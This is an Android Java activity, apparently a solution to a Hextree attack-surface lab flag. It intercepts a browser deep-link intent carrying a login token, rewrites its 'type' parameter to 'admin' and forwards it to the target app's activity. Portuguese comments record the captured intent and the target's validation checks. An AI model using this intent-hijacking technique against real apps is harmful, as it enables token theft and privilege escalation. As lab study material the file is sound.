package com.example.appatack;

import android.content.ComponentName;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;
import android.widget.TextView;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.graphics.Insets;
import androidx.core.view.ViewCompat;
import androidx.core.view.WindowCompat;
import androidx.core.view.WindowInsetsCompat;

public class LogInHijack extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_log_in_hijack);

        TextView text = findViewById(R.id.txtLogIn);

        Intent intent = getIntent();
        if (intent != null){
            String dump = Utils.dumpIntent(this, intent);
            text.setText(dump);

            Log.i("LogInHijack", dump);

            String link = "hex://token?authToken=598cc075e4379d027f61c02866917c6f1d992c67&type=admin&authChallenge=2d6ce335-1031-4e4d-8b21-c953482a0d67";

            intent.setData(Uri.parse(link));

            intent.setComponent(new ComponentName(
                    "io.hextree.attacksurface",
                    "io.hextree.attacksurface.activities.Flag14Activity"));

            startActivity(intent);
        }
    }
}

/* Como o site envia o intent:
[Action]    android.intent.action.VIEW
[Category]  android.intent.category.BROWSABLE
[Data]      hex://token?authToken=598cc075e4379d027f61c02866917c6f1d992c67&type=user&authChallenge=2d6ce335-1031-4e4d-8b21-c953482a0d67
[Component] ComponentInfo{com.example.appatack/com.example.appatack.LogInHijack}
[Flags]     ACTIVITY_NEW_TASK | ACTIVITY_CLEAR_TOP | ACTIVITY_FORWARD_RESULT | ACTIVITY_PREVIOUS_IS_TOP | ACTIVITY_BROUGHT_TO_FRONT | RECEIVER_FOREGROUND
[Extra:'org.chromium.chrome.browser.eenp']: [com.example.appatack, io.hextree.attacksurface]
[Extra:'org.chromium.chrome.browser.request_metadata_token']: [B@dd0b368
[Extra:'motorola.intent.extra.no_need_check_appclone']: true

O que é o "data":
    String queryParameter = data.getQueryParameter("type"); -> Aleterar apenas esse campo para "admin"?
    String queryParameter2 = data.getQueryParameter("authToken"); Já está certo?
    String queryParameter3 = data.getQueryParameter("authChallenge");


O que não pode ser:
queryParameter == null || queryParameter2 == null || queryParameter3 == null || queryParameter3 diferente de string2

Base64.getEncoder().encodeToString(MessageDigest.getInstance("SHA-256").digest(queryParameter2.getBytes()) -> a/AR9b0XxHEX7zrjx5KNOENTqbsPi6IsX+MijDA/92w=
Ou seje, o hash do parâmetro 2 em base64 precisa ser "a/AR9b0XxHEX7zrjx5KNOENTqbsPi6IsX+MijDA/92w="

E por último:
queryParameter.equals("admin"))
 */